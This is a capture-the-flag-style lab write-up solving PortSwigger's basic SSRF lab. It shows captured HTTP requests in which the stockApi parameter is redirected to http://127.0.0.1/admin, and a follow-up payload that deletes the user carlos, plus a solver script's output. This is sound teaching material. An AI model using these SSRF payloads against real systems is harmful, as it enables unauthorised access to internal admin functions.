# Lab: Basic SSRF against the local server

### Instructions

This lab has a stock check feature which fetches data from an internal system.

To solve the lab, change the stock check URL to access the admin interface at `http://localhost/admin` and delete the user `carlos`. 

### Solution

Clicking on a product in the shop we see there is a Check Stock feature. 

We can capture the request in Burp and see how this behaves:

```
POST /product/stock HTTP/1.1
Host: 0a09003e041a7612805830cc006c00db.web-security-academy.net
Cookie: session=oUDvD3HNspIgeBgFJslqnAFGS0SWwq03
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:128.0) Gecko/20100101 Firefox/128.0
Accept: */*
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate, br
Referer: https://0a09003e041a7612805830cc006c00db.web-security-academy.net/product?productId=1
Content-Type: application/x-www-form-urlencoded
Content-Length: 107
Origin: https://0a09003e041a7612805830cc006c00db.web-security-academy.net
Sec-Fetch-Dest: empty
Sec-Fetch-Mode: cors
Sec-Fetch-Site: same-origin
Priority: u=0
Te: trailers
Connection: keep-alive

stockApi=http%3A%2F%2Fstock.weliketoshop.net%3A8080%2Fproduct%2Fstock%2Fcheck%3FproductId%3D1%26storeId%3D1
```

Here we see the check stock feature making a POST to an external site weliketoshop.net

We can test this for SSRF using:

```
POST /product/stock HTTP/2
Host: 0a09003e041a7612805830cc006c00db.web-security-academy.net
Cookie: session=oUDvD3HNspIgeBgFJslqnAFGS0SWwq03
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:128.0) Gecko/20100101 Firefox/128.0
Accept: */*
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate, br
Referer: https://0a09003e041a7612805830cc006c00db.web-security-academy.net/product?productId=1
Content-Type: application/x-www-form-urlencoded
Content-Length: 31
Origin: https://0a09003e041a7612805830cc006c00db.web-security-academy.net
Sec-Fetch-Dest: empty
Sec-Fetch-Mode: cors
Sec-Fetch-Site: same-origin
Priority: u=0
Te: trailers

stockApi=http://127.0.0.1/admin
```

Which reveals an internal admin page that gives us the ability to delete users:

```html
<h1>Users</h1>
<div>
    <span>wiener - </span>
    <a href="/admin/delete?username=wiener">Delete</a>
</div>
<div>
    <span>carlos - </span>
    <a href="/admin/delete?username=carlos">Delete</a>
```

Let's delete the user carlos to mark the lab solved:

```
stockApi=http://127.0.0.1/admin/delete?username=carlos
```

This solves the lab.

### Python Solution

See `ssrf_01.py`.

```
┌──(ryan㉿kali)-[~/PortSwigger_Labs/Server-Side_Request_Forgery/SSRF_01_basic_ssrf_against_the_local_server]
└─$ python ssrf_01.py https://0a9500e50420768880bc3ab5006c00ea.web-security-academy.net/
[*] Performing SSRF to delete user carlos
[+] Lab solved!
```